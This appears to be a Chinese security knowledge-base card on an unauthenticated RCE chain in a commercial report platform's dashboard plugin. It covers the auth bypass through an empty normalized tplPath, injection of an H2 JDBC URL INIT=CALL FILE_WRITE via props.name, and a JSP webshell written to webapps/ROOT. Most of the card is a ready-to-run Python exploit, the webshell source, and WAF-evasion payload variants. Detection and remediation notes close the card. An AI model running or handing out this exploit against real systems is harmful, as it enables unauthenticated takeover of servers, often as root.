---
id: web-java-component-reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce
title: 某国产商用报表平台大屏插件未授权复用包导入链：tplPath=reportlets 归一化空串放行鉴权 → props.name 注入 H2 JDBC URL INIT=CALL FILE_WRITE 任意写 → 写 ROOT webapp JSP（绕只监控 webroot 的 JSP-Monitor）→ 请求触发 RCE
type: scenario
domain: web
path: web/java/component
technique: reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce
tags:
- java
- component
- reportserver
- h2
- jdbc-url
- init-injection
- file-write
- auth-bypass
- unauthenticated
- upload
- jsp
- rce
- tomcat
- jsp-monitor
cve: []
severity: critical
confidence: high
affected_versions: 引擎 < 11.5.16 或 wysiwyg 大屏插件 < 4.15.0（原文：漏洞版本 11.5.15 + 插件 4.13.0；修复需引擎 11.5.16 与插件 4.15.0 同时升级）
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/java/component/web-java-component-reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce/
draft: false
kb_aliases:
- 复用包导入 RCE
- mfvs 复用包
- tplPath=reportlets 鉴权绕过
- 归一化空值放行
- props.name 注入
- H2 INIT CALL FILE_WRITE
- 未授权 upload apply
- DuchampTemplateRequestChecker
- JSP-Monitor 绕过
- 写 ROOT webapp
- 数据连接层出口
- 大屏插件复用包
---

## 一句话结论

某国产商用报表平台的大屏插件把复用包导入接口的鉴权交给 `DuchampTemplateRequestChecker`：`tplPath` 归一化（剥掉 `reportlets` 前缀、去前导 `/`）后为空串即被当作「无需登录的模板访问」直接放行。未授权请求因此可分两步（upload 上传 `.mfvs` 复用包拿 `id` → apply 生效）导入复用包；数据层导入把上传参数 `props.name` 当作临时目录名拼进 H2 JDBC URL（`jdbc:h2:<path>;USER=sa;…`），在 name 结尾放 `;INIT=CALL FILE_WRITE(X'<hex>','<绝对路径>')--` 即于 `testConnection()` 连接建立时执行一条 SQL 写任意文件；把 96 字节 JSP 写进 `webapps/ROOT`（不在只盯 `webroot` 的 JSP-Monitor 监控范围）再 GET 触发即未授权 RCE（官方镜像容器内 uid=0）。全程无 Cookie / Token。

## 原理

- **鉴权归一化空值放行（入口）**：`DuchampTemplateRequestChecker.checkRequest` 从请求取 `tplPath`，`normalize()` 只做两件事——剥掉 `reportlets` 前缀、去掉前导 `/`——然后 `templateId.isEmpty()` 为真就直接 `return true`（语义：空值被当作「无需登录的模板访问」），否则才 `checkTemplatePermission(templateId)`。三种输入：`reportlets` → 空串 → 放行；`reportlets/` → 空串 → 放行；`reportlets/a.cpt` → `a.cpt` → 查权限。`/view/duchamp/reuse/item`、`/view/duchamp/reuse/apply/v2/tpl`、`/view/duchamp/resource/**` 三组端点共用这一个判定。4.15.0 的修复是在归一化之后显式判空返回 false——若只对原始 `tplPath` 加正则，`reportlets/` 变体未必拦得住；判定对象是派生值，派生过程一旦能把非空输入映射成空，白名单与正则预处理都拦不住。
- **两阶段状态机（upload / apply）**：upload 是 multipart（文件字段 `file`，查询串 `tplPath`、`resourceType=mfvs`、`groupPath`、`props` JSON），只保存包与元信息，返回 `{"id":"<uuid>"}`；apply 用 `id` 走 `BizLayerImporterChain`，按附件层 → 实体 → 数据层顺序触发，`path` 参数决定导入落点。upload 阶段不落执行面。
- **`props.name` 生命周期**：name 在上传阶段写入复用项元信息（`ReuseInfo.readXML` 逐标签 `propsMap.put(name, value)`），apply 阶段由 `readInfo().getName()`（`get(PropertyKeyV2.NAME)` → `propsMap.get`）取出，中间没有二次校验。上传时它只是一个名字，apply 打开连接时才起作用。
- **数据层导入 → JDBC URL**：`DBFileImporter.writeDuckFile` 读出包内 `content/data/appdata.mv.db`（内容任意），调用 `localImportAndTestConnect(readInfo().getName(), data)`：先 `ExampleDBFileUtils.importDBFileToLocal(appName, data)` 按 name 建目录落盘（`assets/reuse/import_temp_dir/<appName>/`，位于 `webapps/webroot/WEB-INF` 下），再 `ExampleDBConnectionHelper.local(dbPath).testConnection()` 打开连接。`H2ExampleDB.constructUrl` 用 `String.format("%s:%s;%s", "jdbc:h2", path, "USER=sa;DEFAULT_LOCK_TIMEOUT=5000;MODE=MYSQL;…")` 拼 URL：`path`（含 appName）之后紧跟分号且未转义。H2 把分号后的每一段当连接设置，`INIT` 在连接建立时执行一条 SQL；`testConnection()` 让这条路径不需要后续交互，apply 返回前 INIT 已执行。
- **注入串结构**：`x;INIT=CALL FILE_WRITE(X'<JSP 的 hex>', '/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp')--`
  - 第 1 段：`<WEB-INF>/…/import_temp_dir/x` 作为文件路径；
  - 第 2 段：`;INIT=CALL FILE_WRITE(...)` 连接设置；
  - `--` 注释吞掉自动追加的库名 `/appdata` 与尾部固定设置；
  - 整串经 JSON 转义后放进 `props` 参数，JSON 本体再 URL 编码。
- **为什么只能是单语句（判决实验）**：含 `\;` 的 name 在上传落盘阶段就抛 `FileNotFoundException` 拿不到 id；同一 URL 放两个 `INIT=` 被驱动拒绝（`Duplicate property "INIT" 90066`）；单引号 SQL 里的裸分号会截断设置串（Java 方法体必带分号 → 源码形式 ALIAS 不可用）；只写 `CREATE ALIAS AS $$…$$` 只编译不初始化（JVM 惰性初始化，连接建立时没有执行）；mv.db 预埋 ALIAS 被定制 parser 判语法错误；`CALL 别名()` 要求别名已存在，单次请求不可达。最后落到 **`CALL FILE_WRITE(X'hex','绝对路径')`**：H2 内置函数，单语句、无路径/后缀/大小限制（详见 H2 卡）。
- **定制 H2 的三处加固 + 一个钩子全落空**：插件自带定制 H2（`h2-jdk8-0.1-SNAPSHOT.jar`，基线 2.2.224）：① `Command.checkBeforeUpdate` 语句同时含 `$$` 与 `java` 才拒绝——载荷两个标记都不出现；② `RunScriptCommand.checkSql` 的文件白名单/别名正则只对 `RUNSCRIPT` 生效——CALL 与普通查询不经过它；③ 定制 parser 把单引号源码形式的别名判成语法错误——载荷只有一个 CALL 表达式；④ `ExampleDBClassLoaderHandler.isInterceptAllowed` 对每个 `jdbc:h2:` URL 记一条 `The connection has been intercepted.` 并把驱动换成加固版——不拦 INIT 里的 CALL。加固全部与载荷路径错开，覆盖矩阵里没有一处与 INIT=CALL 相交。
- **JSP-Monitor 只盯 webroot**：`security.enhance` 插件的 JSP-Monitor 以 `ProjectLibrary.getLibHome()` 的父目录为 basePath（= `webapps/webroot`）列子目录监控；策略 `responseStrategy="RENAME"`、`renameSuffix=".blocked"`、`responseDelay=20L`——首次往 `webroot` 写 `.jsp` 会在 1 秒内被改名 `.blocked`。`webapps/ROOT` 是另一个 webapp，不在 WatchPaths 里，写进去的 JSP 不受监控。
- **执行**：JSP 内容 96 字节：`<%=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("c")}).waitFor()%>`；GET `/pwn_fvs.jsp?c=<命令>` → Jasper 编译执行，命令输出重定向回 `webroot` 下再 GET 回读。命令以应用进程权限执行（官方镜像以 root 运行）。
- **唯一性**：服务器导入路径上，唯一能把字符串送进 JDBC URL 的字段就是 `props.name`（`DataLayer.json` 的 TableInfoBean 没有连接 URL 字段；DBReuseTableBean.connection 属于设计器侧查询服务，不在导入路径上）。
- **修复不是单点**：原文在修复版 11.5.17 + 4.15.0 上把三处拦截（`DuchampTemplateRequestChecker.acceptRequest` 放行判定、`JDBCSecurityChecker` URL 检查、`server/conf/web.xml` 的 Disable JSP `security-constraint`）逐一反转后才跑通，缺一处就断在对应环节；官方修复需同时升级引擎 11.5.16 与插件 4.15.0。

## 触发条件

- 目标装有该报表平台的大屏插件（wysiwyg，自带定制 H2；官方镜像自带插件、无需额外配置），引擎 < 11.5.16 或插件 < 4.15.0。
- `/webroot/decision/view/duchamp/**` 可从攻击者网络访问，且网关/WAF 未拦截带 `tplPath=reportlets` 的匿名请求。
- 应用以 Tomcat 部署，`webapps/ROOT` 存在且应用进程可写（官方镜像以 root 运行）；目标 Linux（命令经 `/bin/sh`）。
- apply 时数据层会打开 H2 连接（`testConnection`），不需要后续交互；`USER=sa` 由应用自己拼进 URL，具备 H2 管理员权限。

## 利用步骤

1. 探测：`POST /webroot/decision/view/duchamp/reuse/item?tplPath=reportlets&resourceType=mfvs&groupPath=%5B%5D&props=…` 带任意 multipart 文件；返回 200 `{"id":"…"}` 即鉴权已放行。
2. 构造最小复用包 zip：`resource/info.xml`（structureVersion 2.0 / entityType fvs / envVersion 11.0）、`content/biz/BizLayer.json`、`content/biz/e1/…` 实体文件、`content/biz/attachments/AttachmentLayer.json`（可为空列表）、`content/data/DataLayer.json`（`extraAttributes.example_db_depend_key` 触发数据层）、`content/data/appdata.mv.db`（内容任意）。
3. 构造 `props.name`：`x;INIT=CALL FILE_WRITE(X'<JSP 的 hex>', '/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp')--`，`props={"name":…,"structureVersion":"2.0","envVersion":"11.0"}`，JSON 再 URL 编码。
4. upload → 得 `id`；`POST /webroot/decision/view/duchamp/reuse/apply/v2/tpl?tplPath=reportlets&id=<id>&path=pocout` → 连接建立、INIT 执行、JSP 落盘，返回 `{"applySuccess":true,…}`。
5. `GET /pwn_fvs.jsp?c=(id;hostname)>/usr/local/tomcat/webapps/webroot/pwn_poc_readback.txt 2>&1` 触发，再 `GET /webroot/pwn_poc_readback.txt` 回读。
6. 植入模式（无触发请求）见「变体与关联」。

## PoC

```python
#!/usr/bin/env python3
# 鉴权绕过 → 上传复用包(props.name 注入) → apply → 写 JSP → 触发 → 回读
import io, json, sys, urllib.parse, http.client, zipfile

T = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18081"
WRITE_DIR = "/usr/local/tomcat/webapps/ROOT"          # 绕开只盯 webroot 的 JSP-Monitor
JSP = ('<%=Runtime.getRuntime().exec(new String[]'
       '{"/bin/sh","-c",request.getParameter("c")}).waitFor()%>')

def pack():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("resource/info.xml",
            '<?xml version="1.0" encoding="UTF-8"?><ITEM><structureVersion>2.0</structureVersion>'
            '<name>poc</name><entityType>fvs</entityType><envVersion>11.0</envVersion></ITEM>')
        z.writestr("content/biz/BizLayer.json",
            '{"entityMappings":[{"uuid":"e1","id":"reportlets/poc/main.fvs"}],"staticInfos":[],"attachInfos":[]}')
        z.writestr("content/biz/e1/mainContentFileName.fvs", '{"widgets":[],"version":"1.0"}')
        z.writestr("content/biz/e1/BizEntityInfoBean.json", '{"id":"e1","type":1}')
        z.writestr("content/biz/e1/ReportletMapping.json", '{"mappings":[]}')
        z.writestr("content/biz/attachments/a.env", "x")
        z.writestr("content/biz/attachments/AttachmentLayer.json",
            '{"attachInfos":[{"exportPath":"content/biz/attachments/a.env","originPath":"a.env"}],"staticInfos":[]}')
        z.writestr("content/data/DataLayer.json",
            '{"tableInfos":[],"staticInfos":[],"attachInfos":[],"extraAttributes":{"example_db_depend_key":"1"}}')
        z.writestr("content/data/appdata.mv.db", b"POCDUMMY" * 4)
    return buf.getvalue()

def http(url, method="GET", body=None, ctype=None, timeout=60):
    u = urllib.parse.urlsplit(url)
    c = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=timeout)
    c.request(method, u.path + (("?" + u.query) if u.query else ""),
              body=body, headers={"Content-Type": ctype} if ctype else {})
    r = c.getresponse(); d = r.read(); c.close()
    return r.status, d

name = "x;INIT=CALL FILE_WRITE(X'%s', '%s/pwn.jsp')--" % (JSP.encode().hex().upper(), WRITE_DIR)
props = json.dumps({"name": name, "structureVersion": "2.0", "envVersion": "11.0"})
b = "----poc"
body = (f"--{b}\r\n".encode()
        + b'Content-Disposition: form-data; name="file"; filename="p.mfvs"\r\n'
        + b"Content-Type: application/octet-stream\r\n\r\n" + pack()
        + f"\r\n--{b}--\r\n".encode())
qs = "tplPath=reportlets&resourceType=mfvs&groupPath=%5B%5D&props=" + urllib.parse.quote(props, safe="")
st, d = http(T + "/webroot/decision/view/duchamp/reuse/item?" + qs, "POST", body,
             f"multipart/form-data; boundary={b}")
rid = json.loads(d)["id"]; print("[1] upload", st, rid)
q = urllib.parse.urlencode({"tplPath": "reportlets", "id": rid, "path": "pocout"})
st, d = http(T + "/webroot/decision/view/duchamp/reuse/apply/v2/tpl?" + q, "POST", b"", timeout=120)
print("[2] apply", st, d[:80].decode("utf-8", "replace"))
cmd = "(id; hostname) > /usr/local/tomcat/webapps/webroot/poc.txt 2>&1"
st, _ = http(T + "/pwn.jsp?" + urllib.parse.urlencode({"c": cmd}))
print("[3] trigger", st)
st, d = http(T + "/webroot/poc.txt")
print("[4] readback", st); print(d.decode("utf-8", "replace"))
```

```text
# 关键注入串（明文形态，shape=raw）
x;INIT=CALL FILE_WRITE(X'<JSP 的 hex>', '/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp')--
# props 参数（JSON 转义后再 URL 编码）
props={"name":"x;INIT=CALL FILE_WRITE(X'…','/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp')--","structureVersion":"2.0","envVersion":"11.0"}
```

```jsp
<%-- 96 字节 JSP --%>
<%=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("c")}).waitFor()%>
```

## 变体与关联

- **植入模式（无触发请求）**：三次 `FILE_WRITE` 写 `WEB-INF/web.xml`（`<jsp-file>` 指向 `/WEB-INF/x.env` + `<load-on-startup>`）、`WEB-INF/x.env`（jspInit 声明块）、`conf/Catalina/localhost/z.xml`（`<Context docBase="…/webapps/webroot"/>`），Tomcat autoDeploy 扫描到描述符后部署新上下文、部署期 jspInit 执行——见 [[web-java-component-tomcat-autodeploy-context-descriptor-webxml-jspinit-implant]]。
- **出口 B（附件层）**：`AttachmentLayer.json` 把包内文件写到 WEB-INF（`SafeImportIO`，白名单放行 xml/env）→ 投毒 web.xml → Tomcat 重载 → jspInit 执行，无触发请求——见 [[web-java-component-reportserver-reuse-attachment-webxml-jspinit-reload-rce]]。
- **出口 C（模板实例化）**：模板 XML `class` 属性 → `GeneralXMLTools.readXMLable` → `newInstance`；类文件借 H2 `FILE_WRITE` 复制进 `WEB-INF/classes`——见 [[web-java-component-reportserver-template-class-attr-newinstance-h2-class-copy-rce]]。
- **H2 INIT 单语句 CALL FILE_WRITE 技术细节**（加固覆盖缺口、hex 分块 `||` 拼接、`/*q*/` 斜杠注释绕路径组件 255 字节限制、`--` 注释）——见 [[web-java-component-h2-init-call-file-write-arbitrary-write-hex-chunk]]。
- **stealth / WAF 规避形态**：① props 全量 `\uXXXX` 转义（不出现 SQL/hex/路径/后缀明文）；② hex 切块 `X'…'||X'…'`；③ `CONCAT + CHAR()` 运行期拼后缀（请求里没有 `.jsp` 明文）；④ 小写 + `/*a*/` 注释 + 路由段 `%69` 编码 + apply 参数进 body + 绝对 URI 请求行。示例：`x;init=call /*a*/file_write(X'…'||X'…', concat(/*b*/'/usr/local/tomcat/webapps/ROOT/pwn_fvs', char(46),char(106),char(115),char(112)))--`。检测应落在语义（是否出现 `jdbc:h2:` 连接、是否发生 INIT 执行、是否写 WEB-INF/classes），而不是明文关键字。
- **同族入口**：应用预览 `ExampleUtils.env(envDir)` 同样是 name → path → URL 结构，触发点不同。
- **关联卡**：[[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]（INIT 单语句的 RUNSCRIPT / CREATE ALIAS / JS 触发器）、[[web-java-component-h2-sqli-file-read-file-write]]（FILE_READ/FILE_WRITE 作为 SQL 函数）、[[web-java-component-tomcat-webxml-overwrite-jsp-file-webshell]]（web.xml 投毒）。同产品既有卡：`web/java/component` 下该产品的其它历史漏洞卡。

## 检测与防御

- **网络侧特征**（WAF/IDS）：`/view/duchamp/` 带 `tplPath=reportlets` 且无会话；`props` 解码后含 `;INIT=`、`FILE_WRITE`、`FILE_READ`、`X'0-9A-F{16,}'`；`props` 全量 `\uXXXX` 转义 + 路由段 `%69` 编码；同源 IP 出现 3 组 upload/apply 成对请求 + 1 次 GET 静态 txt。
- **主机侧落点**：`WEB-INF/web.xml` 一旦出现就需解释（本体不带，servlet 走注解）；`WEB-INF` 下新增 `.env`、`.txt` 或内容像 JSP 声明块的文件；`WEB-INF/classes` 下出现业务方不认识的类文件；`WEB-INF/logs` 下有二进制内容；`conf/Catalina/localhost/` 下出现非业务方创建的描述符；`webapps/ROOT/` 下新增 JSP；`webroot/` 下出现等待回读的文件；`assets/reuse/import_temp_dir` 下残留目录名带分号或引号。
- **日志关键字**：`The connection has been intercepted.`（每条 H2 连接都会出现，需与同窗口的 INIT/CALL/FILE_WRITE 一起看）、`HostConfig.deployDescriptor`、`StandardContext.reload`、`JSP-Monitor`。官方镜像 Tomcat 日志是中文 locale，用英文 `Deploying/Reloading` 检索会漏，改搜「部署描述符」「已开始重新加载」。
- **处置**：① 隔离：限制 `/view/duchamp/**` 与 `tplPath=reportlets` 的匿名访问；② 升级：引擎 11.5.16 + 插件 4.15.0 同时升；③ 清理：按落点清单逐项检查并留样；④ 复核：重启后确认类文件不再加载、描述符未再生；落盘物重启后仍会生效（描述符与毒 web.xml 会被重新读取），清理必须覆盖磁盘。
- **修复不是单点**：三处拦截（放行判定、`JDBCSecurityChecker` URL 检查、`conf/web.xml` 的 Disable JSP 约束）缺一处就断在对应环节。
